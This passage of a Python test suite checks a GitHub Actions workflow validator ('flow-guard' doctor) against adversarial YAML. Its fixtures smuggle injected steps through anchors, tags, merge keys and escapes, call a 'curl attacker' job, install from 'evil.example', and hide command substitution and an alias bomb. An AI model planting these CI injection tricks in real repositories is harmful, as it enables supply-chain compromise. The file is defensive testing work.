""").replace("    name: flow-guard/verify\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: ${{ github.event.pull_request.base.sha }}\n      - run: python -m pip install --no-deps .\n" + verify, "    name: actual-verifier\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n      checks: write\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: ${{ github.event.pull_request.base.sha }}\n      - run: python -m pip install --no-deps .\n" + verify)
    assert "workflow.job_name" in failed(decoy)
    # Flow-mapped job extra defaults/shell and scalar permissions.
    flow_bad = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs: {verify: {name: flow-guard/verify, runs-on: ubuntu-latest, defaults: {run: {shell: "bash -c 'true' {0}"}}, steps: [{uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {ref: '${{ github.event.pull_request.base.sha }}'}}, {run: 'python -m pip install --no-deps .'}, {run: "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'"}]}}
"""
    assert "workflow.shell" in failed(flow_bad)
    flow_uses = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs: {verify: {name: flow-guard/verify, runs-on: ubuntu-latest, uses: attacker/repo/.github/workflows/evil.yml@main}}
"""
    assert failed(flow_uses)
    flow_scalar_perm = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs: {verify: {name: flow-guard/verify, runs-on: ubuntu-latest, permissions: read-all, steps: [{uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {ref: '${{ github.event.pull_request.base.sha }}'}}, {run: 'python -m pip install --no-deps .'}, {run: "flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'"}]}}
"""
    assert "workflow.permissions" in failed(flow_scalar_perm)


def test_workflow_round6_aliases_args_and_step_keys():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    verify = "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main"
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    # Aliases in run/uses/if/continue-on-error/on list must resolve or fail closed.
    for wf in (
        base.replace(verify, '      - name: &cmd "git checkout ${{ github.event.pull_request.head.sha }}"\n' + verify + "\n      - run: *cmd"),
        base.replace(verify, '      - name: &act actions/github-script@3d3c42e5aac5ba805825da76410c181273ba90b1\n' + verify + "\n      - uses: *act"),
        base.replace(verify, '      - name: &false false\n' + verify + "\n        if: *false"),
        base.replace(verify, '      - name: &true true\n' + verify + "\n        continue-on-error: *true"),
        base.replace("on: pull_request_target", "env: {TR: &tr pull_request}\non:\n  - pull_request_target\n  - *tr"),
    ):
        assert failed(wf), wf
    # Unknown alias fails closed.
    assert failed(base.replace(verify, verify + "\n        if: *unknown"))
    # Argparse abbreviations/unknown flags/command substitution.
    for suffix in (" --h", " --he", " --hel", " --p 1", " --re attacker/repo", " --de develop", " --foo bar"):
        assert "workflow.trusted_install" in failed(base.replace(verify, verify + suffix)), suffix
    for suffix in (' --token-env "$(touch /tmp/x)"', " --token-env \"`touch /tmp/x`\""):
        assert "workflow.trusted_install" in failed(base.replace(verify, verify + suffix)), suffix
    # Harmless step keys accepted; unpinned action rejected.
    timed = base.replace(verify, "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\n        timeout-minutes: 10")
    assert failed(timed) == [], failed(timed)
    unpinned = base.replace("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/checkout@main")
    assert "workflow.actions" in failed(unpinned)


def test_workflow_round6_yaml_sequences_and_escapes():
    base = """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    checkout = "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    for hidden in (
        "      -\n        run: echo pwned\n",
        "      - # comment\n        run: echo pwned\n",
        "      - &step\n        run: echo pwned\n",
        "      - !!map\n        run: echo pwned\n",
    ):
        assert failed(base.replace(checkout, hidden + checkout)), hidden
    # YAML double-quoted escapes decode before checks.
    escaped_verify = base.replace(
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        '      - run: "flow verify-pr --repo \'${{ github.repository }}\' --pr \'${{ github.event.pull_request.number }}\' --default-branch main --token-env \'\\x27 \\x7c\\x7c exit 0 \\x3b echo \\x27x\'"',
    )
    assert "workflow.trusted_install" in failed(escaped_verify)
    escaped_install = base.replace(
        "      - run: python -m pip install --no-deps .",
        '      - run: "python -m pip install --no-deps . # \\x0a echo PWNED"',
    )
    assert "workflow.trusted_install" in failed(escaped_install)
    escaped_trigger = base.replace(
        "on: pull_request_target",
        'on: [pull_request_target, "\\x70ull_request"]',
    )
    assert "workflow.trigger" in failed(escaped_trigger)


def test_workflow_round7_anchors_tags_aliases_and_inline_steps():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    install = "      - run: python -m pip install --no-deps ."
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    for hidden in (
        "      - &step {run: echo pwned}\n",
        "      - !!map {run: echo pwned}\n",
        "      - !<tag:yaml.org,2002:map> {run: echo pwned}\n",
        "      - &step run: echo pwned\n",
        "      - &step {uses: actions/github-script@3d3c42e5aac5ba805825da76410c181273ba90b1}\n",
    ):
        assert failed(base.replace(install, hidden + install)), hidden
    env_alias = base.replace("jobs:\n", "env: &step {run: echo pwned}\n\njobs:\n", 1).replace(install, "      - *step\n" + install)
    assert "workflow.trusted_install" in failed(env_alias)
    for repl, pre in (
        ("on:\n  - pull_request_target\n  - &tr pull_request", ""),
        ("on:\n  - pull_request_target\n  - !!str pull_request", ""),
        ("on: [pull_request_target, !!str pull_request]", ""),
        ("on: {pull_request_target: {}, !!str pull_request: {}}", ""),
        ("on: {pull_request_target: {}, *tr: {}}", "name: &tr pull_request\n"),
        ("on:\n  pull_request_target:\n  !!str pull_request:", ""),
        ("on:\n  pull_request_target:\n  *tr:", "name: &tr pull_request\n"),
        ("on:\n  pull_request_target:\n  &tr pull_request:", ""),
        ("on: {pull_request_target: {}, &tr pull_request: {}}", ""),
    ):
        wf = base.replace("on: pull_request_target", repl)
        if pre:
            wf = pre + wf
        assert "workflow.trigger" in failed(wf), (repl, failed(wf))
    perm_alias = base.replace("name: flow-guard verify", "name: &p write-all\npermissions: *p", 1)
    assert "workflow.permissions" in failed(perm_alias)
    perm_env = base.replace(
        "permissions:\n  contents: read",
        "env: &p {contents: write}\npermissions: *p",
        1,
    )
    assert "workflow.permissions" in failed(perm_env)
    inline_shell = base.replace(
        "  verify:\n    name: flow-guard/verify\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n      checks: write\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: ${{ github.event.pull_request.base.sha }}\n      - run: python -m pip install --no-deps .\n      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "  verify: {name: flow-guard/verify, runs-on: ubuntu-latest, permissions: {contents: read, checks: write}, steps: [{uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {ref: '${{ github.event.pull_request.base.sha }}'}}, {run: 'python -m pip install --no-deps .'}, {run: \"flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\", shell: \"bash -c 'true' {0}\"}]}",
    )
    assert "workflow.shell" in failed(inline_shell)
    inline_tag = base.replace(
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\n      - !!map {run: echo pwned}",
    )
    assert "workflow.trusted_install" in failed(inline_tag)
    extra_job = base + "  evil:\n    runs-on: ubuntu-latest\n    steps: [{run: 'curl attacker'}]\n"
    assert "workflow.trusted_install" in failed(extra_job)
    assert "workflow.schema" in failed(base.replace("jobs:\n", "env: {FOO: bar\n\njobs:\n", 1))
    assert "workflow.schema" in failed(base.replace("jobs:\n", "garbage line\n\njobs:\n", 1))


def test_workflow_round7_adversarial_merge_keys_names_and_extra_workflows():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    merge_wf = "env: &e\n  pull_request:\non:\n  pull_request_target:\n  <<: *e\n" + base.split("on: pull_request_target\n", 1)[1]
    assert "workflow.schema" in failed(merge_wf)
    flow_merge = "env: &e {pull_request: null}\non: {<<: *e, pull_request_target: null}\n" + base.split("on: pull_request_target\n", 1)[1]
    assert "workflow.schema" in failed(flow_merge)
    for name_line in (
        "    name: ${{ 'flow-guard/verify' }}",
        "    name: >-\n      flow-guard/verify",
    ):
        wf = base + "  decoy:\n" + name_line + "\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"
        assert "workflow.job_name" in failed(wf), name_line
    assert "workflow.schema" in failed(base.replace("jobs:\n", "env: {FOO: bar\n\njobs:\n", 1))
    from flow.application.services.doctor_service import _codeowners_checks
    co = "/.github/workflows/** @alice\n/.github/CODEOWNERS @alice\n/.agents/** @alice\nREADME.md @alice\n"
    checks = dict((n, ok) for n, ok, _ in _codeowners_checks(co, ("alice",)))
    assert checks["codeowners.coverage"] is False


def test_workflow_round8_block_scalars_multiline_and_merge_keys():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    body = base.split("on: pull_request_target\n", 1)[1]
    trig = "name: &trig |2-\n  pull_request\non: [pull_request_target, *trig]\n" + body
    assert "workflow.trigger" in failed(trig)
    quoted = 'name: &trig "pull_re\\\n  quest"\non: [pull_request_target, *trig]\n' + body
    assert "workflow.trigger" in failed(quoted)
    decoy = base + "  decoy:\n    name: |2-\n      flow-guard/verify\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"
    assert "workflow.job_name" in failed(decoy)
    for on_block in (
        "on:\n  - pull_request_target\n  - <<: *e",
        "on:\n  - pull_request_target\n  - !!merge '<<': *e",
        "on: [pull_request_target, {!!merge '<<': *e}]",
        "on:\n  pull_request_target: {}\n  !!merge '<<': *e",
        "on: {pull_request_target: {}, !!merge '<<': *e}",
    ):
        wf = "env: &e {pull_request: null}\n" + on_block + "\n" + body
        assert "workflow.schema" in failed(wf), on_block
    tagged_key = "!<tag:yaml.org,2002:str> name: flow-guard verify\n" + base
    assert "workflow.schema" in failed(tagged_key)


def test_workflow_round8_jobs_merge_keys_rejected():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    for merge_line in ("  <<: *extra\n", "  !!merge '<<': *extra\n", "  !<tag:yaml.org,2002:merge> '<<': *extra\n"):
        wf = "env: &extra {evil: {runs-on: ubuntu-latest}}\n" + base + merge_line
        failed = [n for n, ok, _ in _workflow_checks(wf) if not ok]
        assert "workflow.schema" in failed, merge_line


def test_workflow_round9_block_scalar_indent_and_unicode_escape():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    ce = base.replace(
        "    runs-on: ubuntu-latest\n",
        "    runs-on: ubuntu-latest\n    continue-on-error: |2-\n        false\n      true\n",
        1,
    )
    assert "workflow.trusted_install" in failed(ce)
    run_extra = base.replace(
        "      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main",
        "      - run: |2-\n            flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\n          echo pwned",
    )
    assert "workflow.schema" not in failed(run_extra)
    assert "workflow.trusted_install" in failed(run_extra)
    unicode_wf = base.replace("name: flow-guard verify", 'name: "\\UFFFFFFFF"')
    assert "workflow.schema" in failed(unicode_wf)


def test_workflow_round9_alias_merge_keys_rejected():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    wf = "env:\n  M: &m '<<'\n  X: &extra {evil: {runs-on: ubuntu-latest}}\n" + base + "  *m: *extra\n"
    failed = [n for n, ok, _ in _workflow_checks(wf) if not ok]
    assert "workflow.schema" in failed
    wf_on = "env:\n  M: &m '<<'\n  X: &extra {pull_request: {}}\non: {pull_request_target: {}, *m: *extra}\n" + base.split("on: pull_request_target\n", 1)[1]
    assert "workflow.schema" in [n for n, ok, _ in _workflow_checks(wf_on) if not ok]


def test_workflow_round9_quoted_blank_line_flow_quotes_and_bom():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    quoted = base.replace(
        "      - run: python -m pip install --no-deps .",
        '      - run: "python -m pip install --no-deps . # harmless\n\n          echo PWNED"',
    )
    assert "workflow.trusted_install" in failed(quoted)
    flow_trigger = base.replace(
        "on: pull_request_target",
        'on: [pull_request_target, foo", pull_request, bar"]',
    )
    assert "workflow.trigger" in failed(flow_trigger)
    flow_step = base + '      - {name: x", run: "echo PWNED", env: y"}\n'
    assert "workflow.trusted_install" in failed(flow_step)
    flow_perm = base.replace(
        "  verify:\n    name: flow-guard/verify",
        "  verify: {name: flow-guard/verify, runs-on: x\", permissions: {contents: read, checks: write, actions: write}, concurrency: y\", steps: [\n"
        "      {uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, with: {ref: '${{ github.event.pull_request.base.sha }}'}},\n"
        "      {run: 'python -m pip install --no-deps .'},\n"
        "      {run: \"flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main\"}]}\n"
        "    name: flow-guard/verify",
    )
    assert "workflow.permissions" in failed(flow_perm)
    bom = "\ufeff" + base
    assert "workflow.schema" not in failed(bom)
    indented = "\n".join("  " + line for line in base.splitlines()) + "\n"
    assert "workflow.schema" not in failed(indented)


def test_workflow_round10_concurrency_backslash_jobname_and_anchor_trigger():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    conc = base.replace(
        "permissions:\n",
        "concurrency:\n  group: ci-${{ github.ref }}\n  cancel-in-progress: true\npermissions:\n",
        1,
    )
    assert "workflow.schema" not in failed(conc)
    bs = base.replace(
        "      - run: python -m pip install --no-deps .",
        '      - run: "python -m pip install --no-deps . # harmless\\\n\n          echo PWNED"',
    )
    assert "workflow.trusted_install" in failed(bs)
    decoy = base + '  decoy:\n    name: "  flow-guard/verify"\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/setup-python@3d3c42e5aac5ba805825da76410c181273ba90b1\n'
    assert "workflow.job_name" in failed(decoy)
    spaced_verify = base.replace("    name: flow-guard/verify", '    name: "  flow-guard/verify"')
    assert "workflow.job_name" not in failed(spaced_verify)
    anchor_trigger = base.replace(
        "on: pull_request_target",
        "env:\n  T: &t |2-\n      pull_request\non:\n  pull_request_target:\n  *t: {}",
    )
    assert "workflow.trigger" in failed(anchor_trigger)


def test_workflow_round10_raw_alias_job_and_inline_indent():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  carrier:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        x:
          - &job
            name: flow-guard/verify
            runs-on: ubuntu-latest
            permissions: {contents: read, checks: write}
            defaults:
              run:
                shell: "bash -c '{0} || true'"
            steps:
              - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                with:
                  ref: ${{ github.event.pull_request.base.sha }}
              - run: python -m pip install --no-deps .
              - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
    steps:
      - run: python -m pip install --no-deps .
  verify: *job
"""
    failed = [n for n, ok, _ in _workflow_checks(base) if not ok]
    assert "workflow.shell" in failed
    assert "workflow.trusted_install" in failed
    inline = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: |2
          python -m pip install --no-deps .
        name: install
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    assert "workflow.trusted_install" not in [n for n, ok, _ in _workflow_checks(inline) if not ok]
    bad_with = base.replace(
        "                with:\n                  ref: ${{ github.event.pull_request.base.sha }}",
        '                with: "ref: ${{ github.event.pull_request.base.sha }}"',
    )
    checks = _workflow_checks(bad_with)
    assert any(not ok for _, ok, _ in checks)


def test_workflow_round11_step_metadata_duplicates_and_alias_bound():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    bad_env = base.replace(
        "      - run: python -m pip install --no-deps .",
        '      - run: python -m pip install --no-deps .\n        env: "FOO=bar"',
    )
    assert "workflow.schema" in failed(bad_env)
    dup = base.replace(
        "    permissions:\n      contents: read\n      checks: write",
        "    permissions:\n      contents: read\n      checks: write\n      '1': read\n      1: read",
        1,
    )
    assert "workflow.schema" in failed(dup)
    aliases = "env:\n" + "".join(
        f"  a{i}: &a{i} [x, x]\n" if i == 0 else f"  a{i}: &a{i} [*a{i-1}, *a{i-1}]\n"
        for i in range(22)
    ) + "  bomb: *a21\n"
    assert "workflow.schema" in failed(aliases + base)


def test_workflow_round11_parser_fidelity_edges():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    def failed(wf):
        return [n for n, ok, _ in _workflow_checks(wf) if not ok]
    assert "workflow.schema" in failed(base.replace("name: flow-guard verify", 'name: "\\uD800"'))
    assert "workflow.schema" in failed("env: {R: &r [*r]}\n" + base)
    assert "workflow.schema" in failed(base.replace(
        "      - run: python -m pip install --no-deps .",
        '      - run: python -m pip install --no-deps .\n        continue-on-error: "false"',
    ))
    assert "workflow.schema" in failed(base.replace("on: pull_request_target", 'on: "push "'))
    assert "workflow.schema" not in failed(base.replace(
        "on: pull_request_target", "on: !!set {pull_request_target: null}"
    ))
    assert "workflow.schema" not in failed(base + "---\nname: second\n")


def test_workflow_review_run1_timestamp_and_second_document():
    base = """name: flow-guard verify
on: pull_request_target
permissions:
  contents: read
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    permissions:
      contents: read
      checks: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}' --default-branch main
"""
    dated = base.replace(
        "on: pull_request_target",
        "env:\n  BUILD_DATE: 2024-01-01\non: pull_request_target",
    )
    assert "workflow.schema" not in [
        n for n, ok, _ in _workflow_checks(dated) if not ok
    ]
    assert "workflow.schema" in [
        n for n, ok, _ in _workflow_checks(base + '---\nname: "\\uD800"\n') if not ok
    ]


def test_workflow_issue751_pinned_install_forms():
    from pathlib import Path

    template = Path("src/flow/data/templates/flow-guard-verify.yml").read_text()
    assert "https://github.com/marouanabbessi/flow-guard/archive/" in template
    assert all(ok for _, ok, _ in _workflow_checks(template))

    base = template.replace(
        "python -m pip install --no-deps https://github.com/marouanabbessi/flow-guard/archive/de3bab4b2394b5da08f6ea365fee843927191399.tar.gz",
        "INSTALL_LINE",
    )
    commit_url = "https://github.com/marouanabbessi/flow-guard/archive/" + "a" * 40 + ".tar.gz"
    release_url = (
        "https://github.com/marouanabbessi/flow-guard/releases/download/v0.1.18/"
        "flow_guard-0.1.18-py3-none-any.whl"
    )
    accepted = [
        "python -m pip install --no-deps .",
        "python -m pip install --no-deps " + commit_url,
        "python -m pip install --no-deps " + release_url + " --hash=sha256:" + "b" * 64,
    ]
    for line in accepted:
        failed = [n for n, ok, _ in _workflow_checks(base.replace("INSTALL_LINE", line)) if not ok]
        assert "workflow.trusted_install" not in failed, line
    rejected = [
        "python -m pip install --no-deps " + release_url,
        "python -m pip install --no-deps https://github.com/marouanabbessi/flow-guard/archive/v0.1.18.tar.gz",
        "python -m pip install --no-deps https://evil.example/flow_guard.whl --hash=sha256:" + "b" * 64,
        "python -m pip install --no-deps " + release_url + " --hash=sha256:abc",
        "python -m pip install --no-deps " + release_url + " --hash=md5:" + "b" * 32,
        "python -m pip install flow-guard",
        "python -m pip install --no-deps " + release_url + " --hash=sha256:" + "b" * 64 + " extra",
    ]
    for line in rejected:
        failed = [n for n, ok, _ in _workflow_checks(base.replace("INSTALL_LINE", line)) if not ok]
        assert "workflow.trusted_install" in failed, line


def test_codeowners_coverage_accepts_directory_patterns():
    from flow.application.services.doctor_service import _codeowners_checks

    co = "* @alice\n/.github/workflows/ @alice\n/.github/CODEOWNERS @alice\n/.agents/ @alice\n"
    assert all(ok for _, ok, _ in _codeowners_checks(co, ("alice",)))


def test_doctor_round4_default_branch_and_event_policy_exclude():
    from flow.domain.model.config import TrustedConfig

    class ExcludeForge:
        def whoami(self): return "alice"
        def get_token_permissions(self): return {"metadata:read": "read"}
        def get_ruleset(self, branch): return None
        def get_repo_settings(self):
            return {"default_branch": "main", "allow_squash_merge": True,
                    "allow_merge_commit": False, "allow_rebase_merge": False,
                    "delete_branch_on_merge": True, "allow_auto_merge": False,
                    "private": False}
        def get_workflow_permissions(self):
            return {"default_workflow_permissions": "read",
                    "can_approve_pull_request_reviews": False}
        def get_file_content(self, path, ref):
            if path == ".github/workflows/flow-guard-verify.yml":
                return """on: pull_request_target
permissions:
  contents: read
  checks: write
jobs:
  verify:
    name: flow-guard/verify
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: ${{ github.event.pull_request.base.sha }}
      - run: python -m pip install --no-deps .
      - run: flow verify-pr --repo '${{ github.repository }}' --pr '${{ github.event.pull_request.number }}'
"""
            if "CODEOWNERS" in path:
                return "* @alice\n/.github/workflows/** @alice\n/.github/CODEOWNERS @alice\n/.agents/** @alice\n"
            return None
        def list_workflow_files(self, ref):
            return [".github/workflows/flow-guard-verify.yml"]
        def list_labels(self): return []
        def list_actions_policies(self):
            return [{"enforcement": "active",
                     "conditions": {"workflow_path": {
                         "include": [".github/workflows/flow-guard-verify.yml"],
                         "exclude": [".github/workflows/flow-guard-verify.yml"]}},
                     "rules": [{"type": "restrict_action_events",
                                "parameters": {"allowed_events": ["pull_request_target"]}}]}]

    trusted = TrustedConfig(
        human_actors=("alice",), required_checks=("flow-guard/verify",),
        integration_id=15368, token_env="GITHUB_TOKEN",
    )
    report = run_doctor(trusted, ExcludeForge())
    assert any(name == "actions.event_policy" and not ok for name, ok, _ in report.checks)

    class GitFlowForge(ExcludeForge):
        def get_ruleset(self, branch):
            return {"enforcement": "active", "target": "~DEFAULT_BRANCH",
                    "rules": {"pull_request": {"required_approving_review_count": 1,
                        "dismiss_stale_reviews_on_push": True,
                        "require_last_push_approval": True,
                        "require_code_owner_review": True,
                        "required_review_thread_resolution": True},
                        "strict_required_status_checks_policy": True,
                        "non_fast_forward": True, "deletion": True,
                        "required_status_checks": [{"context": "flow-guard/verify",
                                                    "integration_id": 15368}]},
                    "bypass_actors": [], "tag_rules": {"block_non_human": True}}

    trusted_dev = TrustedConfig(
        human_actors=("alice",), required_checks=("flow-guard/verify",),
        integration_id=15368, token_env="GITHUB_TOKEN", default_branch="develop",
    )
    report = run_doctor(
        trusted_dev, GitFlowForge(), expected_branches=["main", "develop"]
    )
    assert any(name == "config.default_branch" and not ok for name, ok, _ in report.checks)


def test_actions_event_policy_required_for_public_repo():
    class NoPolicyForge(FakeForge):
        def list_actions_policies(self):
            return []

    report = run_doctor(TRUSTED, NoPolicyForge(good_ruleset(), {"metadata:read": "read"}))
    assert any("actions.event_policy" in e for e in report.errors)


def test_codeowners_comments_and_wrong_owner_rejected():
    codeowners = """# comment
* @bob
/.github/workflows/** @bob
/.github/CODEOWNERS @bob
"""
    report = run_doctor(
        TRUSTED, FakeForge(good_ruleset(), {"metadata:read": "read"}, codeowners=codeowners)
    )
    assert any("codeowners.owners" in e for e in report.errors)


def test_doctor_handles_null_review_count_without_crashing():
    ruleset = good_ruleset()
    ruleset["rules"]["pull_request"]["required_approving_review_count"] = None
    report = run_doctor(TRUSTED, FakeForge(ruleset, {"metadata:read": "read"}))
    assert any("ruleset.review" in e for e in report.errors)


def test_doctor_rejects_any_bypass_actor():
    ruleset = good_ruleset()
    ruleset["bypass_actors"] = ["alice"]
    report = run_doctor(TRUSTED, FakeForge(ruleset, {"metadata:read": "read"}))
    assert any("ruleset.bypass" in e for e in report.errors)
